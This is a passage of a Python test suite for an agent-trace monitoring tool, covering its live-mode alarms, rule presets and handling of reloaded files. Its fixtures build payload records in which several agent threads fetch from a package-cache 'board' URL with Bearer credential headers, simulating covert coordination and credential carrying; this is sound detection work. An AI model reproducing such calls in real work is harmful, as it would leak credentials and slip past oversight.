        self.assertTrue(os.path.isfile(os.environ["SWARM_TRACER_RULES"]))
        self.assertEqual([r["id"] for r in out["rules"]], ["quiet-secrets-search", "quiet-carried-credential", "quiet-search-and-carried"])
        self.assertTrue(all(r["preset"] == "quiet" and "written_on" not in r for r in out["rules"]))
        with self.assertRaisesRegex(ValueError, "unknown rule set; the sets are default, quiet"):
            live.rules_post(state, {}, b'{"preset": "nope"}')
        back = live.rules_post(state, {}, b'{"reset": true}')
        self.assertEqual((back["saved"], [r["id"] for r in back["rules"]]), (False, ["watch-harm", "alert-coord2", "baseline-volume"]))
        live.rules_post(state, {}, b'{"preset": "quiet"}')
        self.assertFalse(live.rules_post(state, {}, b'{"preset": "default"}')["saved"])       # "default" is the reset
        got = live.rules_get(state, {})
        self.assertEqual(set(got["presets"]), {"default", "quiet"})
        self.assertEqual(got["presets"]["default"]["rules"], live.DEFAULT_RULES)
        self.assertIsNone(got["presets"]["default"]["note"])
        self.assertIn("one template", got["presets"]["quiet"]["note"])
        self.assertEqual(got["defaults"], live.DEFAULT_RULES)

    def test_a_changed_quiet_rule_loses_the_sets_label(self):
        state = {"session": self.board}
        rules = live.rules_post(state, {}, b'{"preset": "quiet"}')["rules"]
        rules[0]["conditions"] = [{"type": "alarm", "ids": ["new_host_12h"]}]
        out = live.rules_post(state, {}, json.dumps({"rules": rules}).encode())["rules"]
        self.assertNotIn("preset", out[0])
        self.assertEqual(out[0]["written_on"], ["board.jsonl"])
        self.assertEqual(out[1]["preset"], "quiet")
        rows = live.evaluate_rules(self.board, out)["rules"]
        self.assertNotIn("preset_note", rows[0])
        self.assertIn("preset_note", rows[1])
        # a rule that only claims the label does not get it
        self.assertNotIn("preset", live.clean_rule({"name": "x", "preset": "quiet", "conditions": [{"type": "harm_rate", "per_hour": 3}]}))

    def test_rule_rows_say_what_they_rest_on(self):
        rows = {r["id"]: r for r in live.evaluate_rules(self.board, live.clean_rules(json.loads(json.dumps(live.DEFAULT_RULES))))["rules"]}
        self.assertIn("registry_board", rows["watch-harm"]["trust_note"])
        self.assertIn("7 of 7", rows["watch-harm"]["trust_note"])
        self.assertIn("information flow", rows["alert-coord2"]["trust_note"])
        self.assertIn("12 hours of history", rows["baseline-volume"]["trust_note"])
        self.assertEqual((rows["watch-harm"]["record"], rows["watch-harm"]["time"], rows["watch-harm"]["fired"]), ("w1", "2026-07-09 12:00", True))
        self.assertEqual((rows["alert-coord2"]["record"], rows["alert-coord2"]["time"], rows["alert-coord2"]["fired"]), ("r2", "2026-07-09 12:30", True))
        self.assertNotIn("preset_note", rows["watch-harm"])
        quiet = live.evaluate_rules(self.board, live.clean_rules(json.loads(json.dumps(live.QUIET_RULES))))["rules"]
        self.assertTrue(all("one template" in r["preset_note"] for r in quiet))
        self.assertIsNone(live.evaluate_rules(self.board, [live.clean_rule({"name": "h", "conditions": [{"type": "harm_rate", "per_hour": 3}]})])["rules"][0]["trust_note"])


def own_time_rows():
    """Every record has its own time field. Five threads act for 13 hours with no credential in their records, four
    new named actors act in hour 13 (rows[:84]); then each of the five threads shows a credential (rows[84:])."""
    board = "https://pkg.example.net/artifactory/github-remote-cache/zzBOARD"
    rows, last = [], {}

    def rec(thread, h, m, cred=None, f="team/tasks.txt"):
        hd = ", {headers: {'Authorization': 'Bearer [CREDENTIAL %d]'}}" % cred if cred else ""
        rid = "R%04d" % (len(rows) + 1)
        rows.append({"id": rid, "kind": "payload", "parent": last.get(thread), "time": "2026-07-09T%02d:%02d:00Z" % (h, m),
                     "text": "const r = await fetch('%s/%s'%s); console.log(await r.text());" % (board, f, hd)})
        last[thread] = rid
    for h in range(13):
        rec("N0", h, 1, 1)
        for i in range(5):
            rec("L%d" % i, h, 10 + i, None, "public/notes%d.txt" % i)
    for i in range(4):
        rec("K%d" % i, 13, 5 + i, 21 + i)
    rec("N0", 13, 30, 1)
    rec("N0", 14, 5, 1)                       # hour 13 has ended in the data
    for i in range(5):
        rec("L%d" % i, 15, 5 + i, 31 + i, "public/notes%d.txt" % i)
    rec("N0", 16, 5, 1)
    return rows


class LiveRevisionTests(unittest.TestCase):
    """What live mode says when a later analysis changes what an earlier one announced, when the watched file is
    replaced, and when live mode is started again while a load runs."""

    def setUp(self):
        self.d = tempfile.mkdtemp()
        os.environ["SWARM_TRACER_RULES"] = os.path.join(self.d, "rules.json")
        self.clock = os.environ.pop("SWARM_TRACER_ORDER_CLOCK", None)
        self.state = {"session": Session(), "busy": False, "error": None, "lock": threading.Lock()}
        live.LIVE.update({"events": [], "seq": 0})

    def tearDown(self):
        live.live_stop(self.state, {})
        th = live.LIVE.get("thread")
        if th is not None and th.is_alive():
            th.join(20)
        os.environ.pop("SWARM_TRACER_RULES", None)
        os.environ.pop("SWARM_TRACER_ORDER_CLOCK", None)
        if self.clock is not None:
            os.environ["SWARM_TRACER_ORDER_CLOCK"] = self.clock
        shutil.rmtree(self.d, ignore_errors=True)

    def _watch(self, path):
        live.LIVE.update({"path": path, "pack": "code_traces.json", "mapping": {}, "interval": 1,
                          "watching": True, "session": None, "sig": None, "pending": None, "loads": 0,
                          "error": None, "note": None, "inc": None, "incremental": None, "reanalyze_s": 0,
                          "reanalyze_auto": False, "pending_records": 0, "records_read": 0, "read_offset": 0,
                          "last_analysis": 0.0, "analysis_s": None, "facts": None, "rules_now": None, "stop": None,
                          "rules_fp": None, "alarms": 0, "guard": None, "session_at_start": self.state["session"],
                          "after_reset": False})

    def _of(self, *types, since=0):
        return [e for e in live.LIVE["events"] if e["type"] in types and e["seq"] > since]

    def _move_into_place(self, path, recs, array=False):
        """Write the records to a temporary file and move it over path: another inode, as rsync or an editor's save."""
        with open(path + ".tmp", "w", encoding="utf-8") as f:
            f.write(json.dumps(recs) + "\n" if array else "".join(json.dumps(r) + "\n" for r in recs))
        os.replace(path + ".tmp", path)

    # ---------------------------------------------------------------- wording-1
    def test_distinct_actor_alarm_is_withdrawn_on_a_trace_with_its_own_times(self):
        rows = own_time_rows()
        self.assertEqual(len(rows), 90)
        p = os.path.join(self.d, "feed.jsonl")
        append(p, rows[:84])
        self._watch(p)
        self.assertTrue(live.check(self.state))
        self.assertTrue(all(e.time is not None for e in self.state["session"].events))     # no time is an estimate
        got = [e for e in self._of("alarm") if e["alarm"] == "distinct_actors"]
        self.assertEqual(len(got), 1)
        ev = got[0]
        self.assertEqual(ev["time"], "2026-07-09 14:00")
        self.assertNotIn("estimated_times", ev)
        self.assertNotIn("open_hour", ev)
        self.assertNotIn("order_clock", ev)
        # the entry says beforehand that this alarm can still move or be withdrawn, and why
        self.assertTrue(ev["why"].endswith(live.NAMED_LATER))
        self.assertIn("An actor is named from its whole thread", ev["why"])
        self.assertIn("can still move or be withdrawn", ev["why"])
        append(p, rows[84:])                      # the five quiet threads show their credentials
        self.assertTrue(live.check(self.state))
        rev = self._of("alarm_revised")
        self.assertEqual([(e["text"], e["was"]) for e in rev],
                         [("Main alarm withdrawn: Distinct-actor alarm (3 sd, 12 h history)", "2026-07-09 14:00")])
        self.assertEqual(live.live_status(self.state, {})["main_alarms"], 0)

    def test_other_alarms_do_not_carry_the_naming_sentence(self):
        from agenttrace.tests.test_alarm_evidence import new_host_rows
        p = os.path.join(self.d, "feed.jsonl")
        append(p, new_host_rows())
        self._watch(p)
        self.assertTrue(live.check(self.state))
        ev = next(e for e in self._of("alarm") if e["alarm"] == "new_host_12h")
        self.assertNotIn("named from its whole thread", ev["why"])
        self.assertNotIn("estimated", ev["why"])
        # it says the one cause that is left on a trace with its own times: a record that arrives late
        self.assertTrue(ev["why"].endswith(live.LATE_RECORD))
        self.assertEqual(ev["why"].count("can still move or be withdrawn"), 1)
        self.assertEqual(live._alarm_caveats("distinct_actors", {"estimated_times": True}), live.ESTIMATED)   # said once, not twice
        self.assertEqual(live._alarm_caveats("distinct_actors", {}), live.NAMED_LATER)
        self.assertEqual(live._alarm_caveats("volume_6h", {"estimated_times": True}), live.ESTIMATED)
        self.assertEqual(live._alarm_caveats("volume_6h", {}), live.LATE_RECORD)
        # under the order-only clock a later record never stands earlier: the sentence is not said there
        self.assertEqual(live._alarm_caveats("volume_6h", {}, True), live._order_note())

    def test_an_alarm_withdrawn_by_records_that_arrive_late_said_so_beforehand(self):
        # every record has its own time and the first 51 are in time order; then 288 records arrive whose own times
        # lie in hours 1 to 12 (a log shipped late). Neither estimated times nor thread naming is at work here
        board = "https://pkg.example.net/artifactory/github-remote-cache/zzBOARD"
        rows, last = [], {}

        def rec(thread, h, m, cred):
            rid = "R%04d" % (len(rows) + 1)
            rows.append({"id": rid, "kind": "payload", "parent": last.get(thread), "time": "2026-07-09T%02d:%02d:00Z" % (h, m),
                         "text": "const r = await fetch('%s/team/tasks.txt', {headers: {'Authorization': 'Bearer [CREDENTIAL %d]'}}); "
                                 "console.log(await r.text());" % (board, cred)})
            last[thread] = rid
        for h in range(13):
            rec("N0", h, 1, 1)
            rec("N1", h, 2, 2)
        for i in range(12):
            rec("N0", 13, 5 + i, 1)
            rec("N1", 13, 30 + i, 2)
        rec("N0", 14, 5, 1)
        cut = len(rows)
        for h in range(1, 13):
            for i in range(12):
                rec("N0", h, 20 + i, 1)
                rec("N1", h, 40 + i, 2)
        self.assertEqual((cut, len(rows)), (51, 339))
        p = os.path.join(self.d, "feed.jsonl")
        append(p, rows[:cut])
        self._watch(p)
        self.assertTrue(live.check(self.state))
        ev = next(e for e in self._of("alarm") if e["alarm"] == "volume_6h")
        self.assertEqual(ev["time"], "2026-07-09 14:00")
        self.assertNotIn("estimated_times", ev)
        self.assertNotIn("open_hour", ev)
        self.assertTrue(ev["why"].endswith("known at the end of that hour." + live.LATE_RECORD))
        self.assertIn("if a record arrives later with an earlier time", ev["why"])
        append(p, rows[cut:])
        self.assertTrue(live.check(self.state))
        rev = [e for e in self._of("alarm_revised") if e["alarm"] == "volume_6h"]
        self.assertEqual([(e["text"], e["was"]) for e in rev], [("Main alarm withdrawn: Volume alarm (3 sd, 6 h history)", "2026-07-09 14:00")])
        # the withdrawn line names the cause that applies here among its three
        self.assertEqual(rev[0]["why"], live.REVISED)
        self.assertIn("a record can arrive later with an earlier time", live.REVISED)
        self.assertIn("Estimated times and the actor a thread is named by", live.REVISED)

    # ---------------------------------------------------------------- live-reset-1
    def test_a_replaced_file_starts_a_fresh_comparison(self):
        from agenttrace.tests.test_alarm_evidence import new_host_rows, volume_rows
        a, b = new_host_rows(), volume_rows() + [dict(volume_rows()[0], id="V0200", time="2026-07-09 09:30")]
        p = os.path.join(self.d, "feed.jsonl")
        append(p, a)
        self._watch(p)
        self.assertTrue(live.check(self.state))
        self.assertEqual([e["alarm"] for e in self._of("alarm")], ["new_host_12h"])
        seq = live.LIVE["seq"]
        new = os.path.join(self.d, "new.jsonl")
        append(new, b)
        os.replace(new, p)                        # another trace moved into place
        self.assertTrue(live.check(self.state))
        self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq][:2], ["reset", "load"])
        self.assertEqual(self._of("alarm_revised", "alert_revised", "records"), [])   # nothing of A is compared with B
        alarms = self._of("alarm", since=seq)
        self.assertEqual([e["alarm"] for e in alarms], ["volume_6h"])
        self.assertTrue(all(e["initial"] is True for e in alarms))
        fresh = {r["id"] for r in live.evaluate_rules(self.state["session"])["rules"] if r["fired"]}
        self.assertTrue(fresh)
        alerts = self._of("alert", since=seq)
        self.assertEqual({e["rule"] for e in alerts}, fresh)            # B's fired rules are announced
        self.assertTrue(all(e["initial"] is True for e in alerts))
        self.assertTrue(all(e["initial"] is True for e in self._of("sign", since=seq)))
        self.assertIs(live.LIVE["after_reset"], False)
        # truncated in place to its first records: again a first load, nothing withdrawn
        seq = live.LIVE["seq"]
        with open(p, "w", encoding="utf-8") as f:
            f.write("".join(json.dumps(r) + "\n" for r in b[:5]))
        self.assertTrue(live.check(self.state))
        self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq][:2], ["reset", "load"])
        self.assertEqual(self._of("alarm_revised", "alert_revised"), [])
        self.assertEqual(live.live_status(self.state, {})["main_alarms"], 0)

    def test_an_emptied_file_that_fills_again_is_a_first_load_and_live_mode_goes_on(self):
        from agenttrace.tests.test_alarm_evidence import new_host_rows
        p = os.path.join(self.d, "feed.jsonl")
        append(p, new_host_rows())
        self._watch(p)
        self.assertTrue(live.check(self.state))
        seq = live.LIVE["seq"]
        open(p, "w").close()
        self.assertFalse(live.check(self.state))                       # nothing to analyze yet
        self.assertIs(live.LIVE["after_reset"], True)
        append(p, new_host_rows())
        self.assertTrue(live.check(self.state))
        self.assertTrue(live.LIVE["watching"])                         # not "another dataset was loaded in the app"
        self.assertEqual(self._of("stopped"), [])
        self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq][:2], ["reset", "load"])
        self.assertEqual([(e["alarm"], e["initial"]) for e in self._of("alarm", since=seq)], [("new_host_12h", True)])
        self.assertEqual(self._of("alarm_revised"), [])

    def test_behaviour_lines_start_again_after_a_reset(self):
        # the set of records already announced belongs to the file before: a first load tells none of it
        prev = {"changes": {"R1": {}}, "changes_told": {"R1", "R2"}}
        new = {"changes": {"R1": {"record": "R1", "why": "w", "time": "t", "actor": None},
                           "R9": {"record": "R9", "why": "w", "time": "t", "actor": None}}}
        live._diff_changes(None, new, True)       # what _load_once does after a reset: prev is None
        self.assertEqual([(e["count"], e["initial"]) for e in self._of("behaviour")], [(2, True)])
        self.assertEqual(new["changes_told"], {"R1", "R9"})
        live.LIVE.update({"events": [], "seq": 0})
        live._diff_changes(prev, dict(new), False)                     # an ordinary later load: only R9 is new
        self.assertEqual([e["record"] for e in self._of("behaviour")], ["R9"])

    def test_a_whole_file_reload_with_no_record_in_common_is_a_fresh_comparison(self):
        from agenttrace.tests.test_alarm_evidence import new_host_rows, volume_rows
        p = os.path.join(self.d, "feed.json")     # one JSON array: read whole on each change, no offset to go by
        with open(p, "w", encoding="utf-8") as f:
            f.write(json.dumps(new_host_rows()) + "\n")
        self._watch(p)
        self.assertTrue(live.check(self.state))
        self.assertEqual([e["alarm"] for e in self._of("alarm")], ["new_host_12h"])
        seq = live.LIVE["seq"]
        with open(p, "w", encoding="utf-8") as f:
            f.write(json.dumps(volume_rows()) + "\n")
        self.assertTrue(live.check(self.state))
        after = [e for e in live.LIVE["events"] if e["seq"] > seq]
        self.assertEqual([e["type"] for e in after][:2], ["reset", "load"])
        self.assertIn("No record of the previous load is in this one", after[0]["text"])
        self.assertEqual(self._of("alarm_revised", "alert_revised"), [])
        self.assertTrue(all(e["initial"] is True for e in self._of("alarm", since=seq)))
        # the same file growing is compared as before: no reset, no second "load" line
        seq = live.LIVE["seq"]
        with open(p, "w", encoding="utf-8") as f:
            f.write(json.dumps(volume_rows() + [dict(volume_rows()[0], id="V0200", time="2026-07-09 09:30")]) + "\n")
        self.assertTrue(live.check(self.state))
        self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq], ["records"])

    # ---------------------------------------------------------------- a-new-1
    def test_a_feed_that_grows_by_rename_is_the_same_trace_grown(self):
        # each update is written to a temporary file and moved into place: another inode every time
        live.save_rules(json.loads(json.dumps(live.DEFAULT_RULES)) + [
            {"id": "da", "name": "On the distinct-actor alarm", "severity": "alert",
             "conditions": [{"type": "alarm", "ids": ["distinct_actors"]}]}])
        for with_ids in (True, False):            # records without ids are named by their position: ids cannot tell
            rows = own_time_rows() if with_ids else [{k: v for k, v in r.items() if k not in ("id", "parent")} for r in own_time_rows()]
            p = os.path.join(self.d, "feed.jsonl" if with_ids else "noid.jsonl")
            live.LIVE.update({"events": [], "seq": 0})
            self._move_into_place(p, rows[:40])
            self._watch(p)
            self.assertTrue(live.check(self.state))
            self.state["session"].load_id = 7     # the number the server gives a first analysis
            inode, seq = os.stat(p).st_ino, live.LIVE["seq"]
            self._move_into_place(p, rows[:84])
            self.assertNotEqual(os.stat(p).st_ino, inode)
            self.assertTrue(live.check(self.state))
            after = [e for e in live.LIVE["events"] if e["seq"] > seq]
            self.assertEqual(self._of("reset", "load", since=seq), [], with_ids)
            self.assertEqual([(e["type"], e["count"]) for e in after if e["type"] == "records"], [("records", 44)])
            told = [e for e in after if e["type"] in ("sign", "alarm", "alert")]
            self.assertTrue(all("initial" not in e for e in told))       # new lines, not a first load's
            if with_ids:      # (without ids no thread forms, so the distinct-actor alarm does not fire)
                self.assertEqual([e["alarm"] for e in told if e["type"] == "alarm"], ["distinct_actors"])
                self.assertEqual([e["rule"] for e in told if e["type"] == "alert"], ["da"])   # the app raises a toast for it
            self.assertEqual(self.state["session"].load_id, 7)          # the same dataset to the page: it keeps its filters
            self.assertIs(live.LIVE["after_reset"], False)
            self.assertEqual(live.LIVE["records_read"], 84)
            # the same inode check still finds a file of another trace moved into place, longer or not
            seq = live.LIVE["seq"]
            other = [dict(r, text=r["text"].replace("zzBOARD", "zzOTHER")) for r in rows]
            self._move_into_place(p, other)
            self.assertTrue(live.check(self.state))
            self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq][:2], ["reset", "load"], with_ids)
            self.assertIn("replaced by another file", self._of("reset", since=seq)[0]["text"])
            self.assertIsNone(self.state["session"].load_id)            # another dataset: the server numbers it anew

    def test_the_running_digest_covers_every_byte_read(self):
        p = os.path.join(self.d, "feed.jsonl")
        append(p, rows(0, 6))
        inc = live._new_inc(p)
        self.assertEqual(live._read_new(inc, p), (6, None))
        append(p, rows(6, 9))
        with open(p, "ab") as f:
            f.write(b'{"id": "half')                                     # a line still being written is not read
        self.assertEqual(live._read_new(inc, p), (3, None))
        import hashlib
        with open(p, "rb") as f:
            data = f.read()
        self.assertEqual(inc["digest"].hexdigest(), hashlib.sha256(data[:inc["offset"]]).hexdigest())
        self.assertTrue(live._same_start(p, inc))
        q = os.path.join(self.d, "other.jsonl")
        with open(q, "wb") as f:
            f.write(data[:inc["offset"] - 2] + b"X\n")                   # as long, one byte different
        self.assertFalse(live._same_start(q, inc))
        with open(q, "wb") as f:
            f.write(data[:10])                                           # shorter than what was read
        self.assertFalse(live._same_start(q, inc))

    # ---------------------------------------------------------------- merge:F1
    def test_a_whole_file_replaced_by_records_without_ids_is_a_fresh_comparison(self):
        from agenttrace.tests.test_alarm_evidence import new_host_rows, volume_rows
        strip = lambda recs: [{k: v for k, v in r.items() if k not in ("id", "parent")} for r in recs]
        a, b = strip(new_host_rows()), strip(volume_rows())
        p = os.path.join(self.d, "feed.json")     # one JSON array, read whole on each change; records named by position
        self._move_into_place(p, a, array=True)
        self._watch(p)
        self.assertTrue(live.check(self.state))
        self.state["session"].load_id = 7
        first_ids = set(self.state["session"].by_id)
        self.assertEqual([e["alarm"] for e in self._of("alarm")], ["new_host_12h"])
        seq = live.LIVE["seq"]
        self._move_into_place(p, b, array=True)
        self.assertTrue(live.check(self.state))
        self.assertTrue(first_ids & set(self.state["session"].by_id))          # the ids overlap: positions, not names
        after = [e for e in live.LIVE["events"] if e["seq"] > seq]
        self.assertEqual([e["type"] for e in after][:2], ["reset", "load"])
        self.assertRegex(after[0]["text"], r"^\d+ of \d+ records sampled from the previous load read differently in this one")
        self.assertIn("the path holds another trace now", after[0]["text"])
        self.assertEqual(self._of("alarm_revised", "alert_revised", "records", since=seq), [])   # two files are not compared
        self.assertEqual([(e["alarm"], e["initial"]) for e in self._of("alarm", since=seq)], [("volume_6h", True)])
        self.assertIsNone(self.state["session"].load_id)                       # the page drops the first file's filters
        # the same records with more after them: growth, as before
        self.state["session"].load_id = 8
        seq = live.LIVE["seq"]
        grown = b + [dict(b[0], time="2026-07-09 09:30")]
        self._move_into_place(p, grown, array=True)
        self.assertTrue(live.check(self.state))
        self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq], ["records"])
        self.assertEqual(self.state["session"].load_id, 8)
        # one record edited in place is not another trace
        seq = live.LIVE["seq"]
        edited = [dict(r) for r in grown]
        edited[3]["text"] += " // checked"
        self._move_into_place(p, edited, array=True)
        self.assertTrue(live.check(self.state))
        self.assertEqual(self._of("reset", "load", since=seq), [])
        self.assertEqual(self.state["session"].load_id, 8)

    def test_the_record_sample_uses_a_digest_that_is_the_same_in_every_process(self):
        import hashlib
        from agenttrace.model import Event
        e = Event(id="x:1", text="curl http://a.example", kind="payload")
        self.assertEqual(live._record_digest(e), hashlib.sha256(b"payload\x00curl http://a.example").hexdigest()[:20])
        code = ("from agenttrace import live; from agenttrace.model import Event; "
                "print(live._record_digest(Event(id='x:1', text='curl http://a.example', kind='payload')))")
        for seed in ("1", "2"):                   # hash() of a text differs between these two processes
            out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, cwd=os.path.dirname(PKG),
                                 env=dict(os.environ, PYTHONHASHSEED=seed)).stdout.strip()
            self.assertEqual(out, live._record_digest(e))

        class S:
            pass
        s = S()
        s.events = [Event(id=f"n:{i}", text=f"t{i}", kind="k") for i in range(1000)]
        s.by_id = {e.id: e for e in s.events}
        sample = live._sample(s)
        self.assertEqual(len(sample), live.SAMPLE_RECORDS)
        self.assertIn("n:0", sample)
        self.assertIn("n:999", sample)
        prev = {"ids": set(s.by_id), "sample": sample}
        self.assertIsNone(live._other_trace(prev, s))
        t = S()
        t.events = [Event(id=f"n:{i}", text=f"other {i}", kind="k") for i in range(300)]     # shorter, same ids, other content
        t.by_id = {e.id: e for e in t.events}
        why = live._other_trace(prev, t)
        k = sum(1 for rid in sample if rid in t.by_id)
        self.assertEqual(why, f"{k} of {k} records sampled from the previous load read differently in this one (same ids, other content)")
        u = S()
        u.events = [Event(id=f"m:{i}", text=f"t{i}", kind="k") for i in range(5)]
        u.by_id = {e.id: e for e in u.events}
        self.assertEqual(live._other_trace(prev, u), "No record of the previous load is in this one")

    # ---------------------------------------------------------------- a-new-2
    def test_a_pack_that_was_chosen_automatically_is_chosen_again_after_a_reset(self):
        import agenttrace
        with open(os.path.join(os.path.dirname(agenttrace.__file__), "samples", "mcp_toolcalls.jsonl"), encoding="utf-8") as f:
            other = [json.loads(line) for line in f if line.strip()]
        code = own_time_rows()
        fresh = Session()
        q = os.path.join(self.d, "fresh.jsonl")
        append(q, other)
        fresh.load(q, "auto", {}, "fresh.jsonl")
        self.assertEqual(fresh.pack_choice["pack"], "generic.json")
        for name, array in (("feed.jsonl", False), ("feed.json", True)):   # read incrementally; read whole on each change
            p = os.path.join(self.d, name)
            live.LIVE.update({"events": [], "seq": 0})
            self._move_into_place(p, code, array)
            self._watch(p)
            live.LIVE.update({"pack": "auto", "pack_auto": None})
            self.assertTrue(live.check(self.state))
            self.assertEqual(live.LIVE["pack"], "code_traces.json")
            first = self._of("pack")
            self.assertEqual(len(first), 1)
            self.assertTrue(first[0]["text"].startswith("Pack chosen from the first 90 records: "))   # as it has always read
            seq = live.LIVE["seq"]
            self._move_into_place(p, other, array)
            self.assertTrue(live.check(self.state))
            self.assertEqual(live.LIVE["pack"], "generic.json", name)       # what a first load of this file chooses
            self.assertEqual(self.state["session"].pack.name, fresh.pack.name)
            self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq][:3], ["reset", "pack", "load"], name)
            again = self._of("pack", since=seq)[0]["text"]
            self.assertTrue(again.startswith(f"Pack chosen again, from the first {len(other)} records of the trace that is there now: "
                                             + fresh.pack.name), again)
            # the load line counts what a first load of the new file counts
            self.assertEqual(self._of("load", since=seq)[0]["text"],
                             f"Loaded {len(fresh.events):,} records, {len({a for a, k in fresh.actor.values() if k != 'run'}):,} named actors, "
                             f"{len(fresh.flow['_deliveries']):,} messages, {len(live._facts(fresh)['signs']):,} warning signs already present.")
        # a pack the user named stays after a reset
        p = os.path.join(self.d, "named.jsonl")
        self._move_into_place(p, code)
        self._watch(p)                            # pack code_traces.json, named
        live.LIVE["pack_auto"] = None
        self.assertTrue(live.check(self.state))
        seq = live.LIVE["seq"]
        self._move_into_place(p, other)
        self.assertTrue(live.check(self.state))
        self.assertEqual(live.LIVE["pack"], "code_traces.json")
        self.assertEqual([e["type"] for e in live.LIVE["events"] if e["seq"] > seq][:2], ["reset", "load"])
        self.assertEqual(self._of("pack", since=seq), [])
        # the mark belongs to one path and one pack: a mark left by another watch says nothing about this one
        live.LIVE["pack_auto"] = (os.path.join(self.d, "elsewhere.jsonl"), "code_traces.json")
        self.assertFalse(live._pack_was_chosen())
        live.LIVE["pack_auto"] = (p, "code_traces.json")
        self.assertTrue(live._pack_was_chosen())
        live.LIVE["pack_auto"] = None

    # ---------------------------------------------------------------- live-race-1
    def test_a_load_that_finishes_after_a_restart_is_dropped(self):
        import time
        from unittest import mock
        from agenttrace.tests.test_alarm_evidence import new_host_rows, volume_rows
        a, b = os.path.join(self.d, "a.jsonl"), os.path.join(self.d, "b.jsonl")
        append(a, new_host_rows())
        append(b, volume_rows())
        self._watch(a)
        stop_a = threading.Event()
        live.LIVE["stop"] = stop_a
        started, release, calls = threading.Event(), threading.Event(), []
        real = Session._analyze

        def slow(sess, *args, **kw):
            calls.append(1)
            if len(calls) == 1:                   # the first file's analysis is still running when live mode restarts
                started.set()
                release.wait(20)
            return real(sess, *args, **kw)
        with mock.patch.object(Session, "_analyze", slow):
            first = threading.Thread(target=live.check, args=(self.state, stop_a))
            first.start()
            self.assertTrue(started.wait(10))
            live.live_start(self.state, {}, json.dumps({"path": b, "pack": "code_traces.json", "interval_s": 0.2}).encode())
            seq = next(e["seq"] for e in live.LIVE["events"] if e["type"] == "started")
            release.set()
            first.join(20)
            deadline = time.time() + 20
            while live.LIVE["loads"] < 1 and time.time() < deadline:
                time.sleep(0.02)
        live.live_stop(self.state, {})
        self.assertEqual(live.LIVE["loads"], 1)
        loads = self._of("load", since=seq)
        self.assertEqual([e["count"] for e in loads], [len(volume_rows())])     # the second file's, and only that
        self.assertEqual(self._of("records", "alarm_revised", "alert_revised", "error", since=seq), [])
        alarms = self._of("alarm", since=seq)
        self.assertNotIn("new_host_12h", [e["alarm"] for e in alarms])           # the first file's alarm is not shown
        self.assertTrue(alarms and all(e["initial"] is True for e in alarms))
        self.assertTrue(all(e["initial"] is True for e in self._of("alert", since=seq)))
        self.assertTrue(all(e.id.startswith("V") for e in self.state["session"].events))
        self.assertTrue(live._stale(stop_a))
        self.assertFalse(live._stale(live.LIVE["stop"]))
        self.assertFalse(live._stale(None))                                      # stepped by hand: never stale
        self.assertFalse(live.check(self.state, stop_a))                         # a stale thread does nothing more

    def test_a_plain_stop_lets_the_running_load_finish(self):
        from agenttrace.tests.test_alarm_evidence import new_host_rows
        p = os.path.join(self.d, "feed.jsonl")
        append(p, new_host_rows())
        self._watch(p)
        stop = threading.Event()
        live.LIVE["stop"] = stop
        stop.set()                                # Stop was pressed; LIVE["stop"] is still this event
        self.assertTrue(live.check(self.state, stop))
        self.assertEqual(live.LIVE["loads"], 1)

    # ---------------------------------------------------------------- order-clock-alarm-1
    def test_alarm_line_under_the_order_only_clock_has_no_time_and_says_what_an_hour_is(self):
        from agenttrace.tests.test_alarm_evidence import call
        rows = [call(f"R{i:04d}", 0, 401 + i % 2) for i in range(725)]
        rows += [call("R0725", 0, 401, url="http://brand-new-host.example.org/latest"), call("R0726", 0, 402)]
        for r in rows:
            del r["time"]                         # an undated trace
        os.environ["SWARM_TRACER_ORDER_CLOCK"] = "1"
        p = os.path.join(self.d, "feed.jsonl")
        append(p, rows)
        self._watch(p)
        self.assertTrue(live.check(self.state))
        self.assertTrue(self.state["session"].order_clock)
        ev = next(e for e in self._of("alarm") if e["alarm"] == "new_host_12h")
        self.assertEqual(ev["record"], "R0725")
        self.assertNotIn("time", ev)              # a position in the file is not shown as a time
        self.assertIs(ev["order_clock"], True)
        self.assertTrue(ev["why"].endswith("Times here are positions in the file (order-only clock): 12 h means 720 records."))
        self.assertNotIn("arrives later", ev["why"])      # a later record never stands earlier in the file
        # sign and alert lines keep the time they have always carried (a position written as a time) and now say
        # what it is, in a key of their own
        told = self._of("sign", "alert")
        self.assertTrue([e for e in told if e["type"] == "sign"])
        self.assertTrue([e for e in told if e["type"] == "alert"])
        for e in told:
            self.assertIs(e["order_clock"], True, e["text"])
            self.assertTrue(e["time"].startswith("2000-01-01"), e["text"])
        # a moved or withdrawn line under the clock carries no time either
        live.LIVE.update({"events": [], "seq": 0})
        row = {"id": "volume_6h", "name": "Volume", "t": 3600.0, "time": "2000-01-01 01:00", "record": None}
        base = {"ids": set(), "actors": set(), "messages": 0, "pairs": set(), "signs": {}, "records": 10, "order_clock": True}
        live._diff_alarms(dict(base, alarms={"volume_6h": row}), dict(base, alarms={"volume_6h": dict(row, t=7200.0, time="2000-01-01 02:00")}), False)
        live._diff_alarms(dict(base, alarms={"volume_6h": row}), dict(base, alarms={}), False)
        rev = self._of("alarm_revised")
        self.assertEqual([e["text"] for e in rev], ["Main alarm moved: Volume", "Main alarm withdrawn: Volume"])
        for e in rev:
            self.assertNotIn("time", e)
            self.assertNotIn("was", e)
            self.assertIn("positions in the file", e["why"])
        # a moved or withdrawn alert under the clock is marked too; its older keys are as they were
        live.LIVE.update({"events": [], "seq": 0})
        rule = lambda fired, t=None, time=None: {"id": "r", "name": "Rule", "severity": "alert", "enabled": True, "fired": fired,
                                                 "t": t, "time": time, "record": None, "actors": [], "why": "w"}
        live._diff_alerts(dict(base, alarms={}), [rule(True, 7200.0, "2000-01-01 02:00")], [rule(True, 3600.0, "2000-01-01 01:00")], False)
        live._diff_alerts(dict(base, alarms={}), [rule(False)], [rule(True, 3600.0, "2000-01-01 01:00")], False)
        got = self._of("alert_revised")
        self.assertEqual([(e["text"], e.get("time"), e["was"], e["order_clock"]) for e in got],
                         [("Alert moved: Rule", "2000-01-01 02:00", "2000-01-01 01:00", True),
                          ("Alert withdrawn: Rule", None, "2000-01-01 01:00", True)])
        # and with a trace that has times, none of these lines carries the key
        live.LIVE.update({"events": [], "seq": 0})
